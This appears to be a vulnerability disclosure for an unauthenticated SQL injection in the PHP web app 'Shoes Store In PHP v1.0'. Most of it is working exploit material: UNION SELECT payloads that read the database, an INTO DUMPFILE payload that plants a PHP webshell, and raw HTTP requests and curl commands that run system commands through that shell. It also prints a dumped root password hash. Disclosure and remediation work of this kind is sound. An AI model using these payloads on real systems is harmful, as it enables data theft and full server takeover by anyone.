# Shoes Store In PHP — Unauthenticated SQL Injection leading to RCE

| | |
|---|---|
| Product | Shoes Store In PHP v1.0 |
| Vendor | https://code-projects.org/ |
| Download | https://code-projects.org/shoes-store-in-php-css-js-and-mysql-free-download/ |
| Vulnerability | SQL Injection (UNION-based) → Arbitrary File Write → **RCE** |
| CWE | CWE-89 |
| Authentication | none required |
| CVSS 3.1 | **9.8 Critical** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |

## Vendor

https://code-projects.org/

## Download

https://code-projects.org/shoes-store-in-php-css-js-and-mysql-free-download/

## Vulnerable files

- `store.php` — entry point, POST parameter `storeId`
- `storeClass.php` — sink `getInfoById()` (line 30–36)

## Root cause

`storeId` is concatenated into the SQL statement inside a single-quoted string, with no casting, escaping or prepared statement:

```php
/* store.php:17 */
if(isset($_POST['storeId'])){
    $someStore->getInfoById($_POST['storeId']);
}

/* storeClass.php:35 */
$sql = "SELECT * FROM `shoes`, `store`
        WHERE '$id'=`store`.`id`&&`store`.`id`=`shoes`.`id`";
$result = $conn->getConnection()->query($sql);
```

An attacker only needs to break out with `'` and either comment the remainder (`#`, `-- `) or re-balance the quotes, then append a `UNION SELECT`.

<img width="617" height="640" alt="image-20261205222520262" src="https://github.com/user-attachments/assets/c9c90dc3-42c1-4e06-8be5-4b4c3901880f" />

<img width="834" height="626" alt="image-20261205222503986" src="https://github.com/user-attachments/assets/c5fb2cb2-87f0-4a54-b784-6ce5e3315533" />

## Injection structure

- Column count **5**: `shoes.id, shoes.model, shoes.price, store.id, store_name`
- Only the **first** row is echoed (`fetchObject()` once) → use `GROUP_CONCAT()` or `LIMIT 1 OFFSET n`
- `store.id` (4th) has the same name as `shoes.id` (1st) and overwrites it, so the page prints the **4th, 2nd, 5th, 3rd** column.

## POC

### 1. Confirm the injection

```
storeId=1' OR 1=1 OR '1'='1
```

### 2. Extract data

```
storeId=x' UNION SELECT 1,user(),1,2,database() FROM `store`,`shoes` WHERE '1'='1
```

```
storeId=x' UNION SELECT 1,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()),1,2,'t' FROM `store`,`shoes` WHERE '1'='1
```

> `x'` must not be `1'`: `'1'` is TRUE, so the original query returns rows first and the injected row is never printed. `x'` is `0` (FALSE), so the injected row is the first one.

### 3. From SQL injection to RCE

The DB account has the `FILE` privilege and `@@secure_file_priv` is empty, so a PHP webshell can be written into the web root:

```
storeId=x' UNION SELECT '','<?php system($_GET["c"]); ?>','','','' INTO DUMPFILE 'D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/poc_cmd.php' #
```

`INTO DUMPFILE` writes exactly the injected string (no column separators), producing a clean webshell:

```php
<?php system($_GET["c"]); ?>
```

Every following request then executes a system command:

```
GET /poc_cmd.php?c=whoami HTTP/1.1
Host: shoesstore
```

Raw request of the injection step:

```
POST /store.php HTTP/1.1
Host: shoesstore
Content-Type: application/x-www-form-urlencoded

storeId=x%27+UNION+SELECT+%27%27%2C%27%3C%3Fphp+system%28%24_GET%5B%22c%22%5D%29%3B+%3F%3E%27%2C%27%27%2C%27%27%2C%27%27+INTO+DUMPFILE+%27D%3A%2Fphpstudy_pro%2FWWW%2FShoes_Store_IN_PHP%2Fpoc_cmd.php%27+%23
```

Equivalent curl:

```bash
# 1) write the webshell
curl -sS "http://shoesstore/store.php" --data-urlencode \
  "storeId=x' UNION SELECT '','<?php system(\$_GET[\"c\"]); ?>','','','' INTO DUMPFILE 'D:/phpstudy_pro/WWW/Shoes_Store_IN_PHP/poc_cmd.php' #"

# 2) execute commands
curl -sS "http://shoesstore/poc_cmd.php?c=whoami"
```

## Evidence

Command execution results:

| Command | Outpu |
|---|---|
| `echo RCE_OK` | `RCE_OK`         |
| `hostname` | `DESKTOP-1xsadfw |

Data read out through the same injection:

```
user()      : root@localhost
database()  : shoesstore
@@version   : 5.7.26-log
tables      : brands, shoes, store
mysql.user  : root:*81F5E21E35407D884A6CD4A731AEBFB6AF209E1B
```

<img width="1567" height="638" alt="image-20261205220719714" src="https://github.com/user-attachments/assets/276667e2-bb81-4d73-a58f-483922dd6a92" />

<img width="1920" height="972" alt="image-20261205220327182" src="https://github.com/user-attachments/assets/d52cfd64-fad4-4ea8-8c99-10822512588f" />

<img width="1832" height="926" alt="image-20261205222439270" src="https://github.com/user-attachments/assets/c6954ae8-bc5e-4b33-bee7-b73c4ac0a89a" />

## Impact

- Full database read: schema, business data, account password hashes
- Arbitrary file write into the web root → PHP execution → **remote code execution** as the web service account
- Unauthenticated: any visitor can exploit it

## Remediation

- Use prepared statements (`PDO::prepare()` + bound parameters) instead of string concatenation
- Validate `storeId` as an integer (`FILTER_VALIDATE_INT`)
- Do not echo SQL errors (`ERRMODE_SILENT`, disable `display_errors`)
- Least privilege: revoke `FILE`, drop `root`, keep `secure_file_priv` off the web root
- Remove write permission on the application directory from the web/DB service account

## References

- https://code-projects.org/shoes-store-in-php-css-js-and-mysql-free-download/
- OWASP Top 10 2021 — A03:2021 Injection
- CWE-89
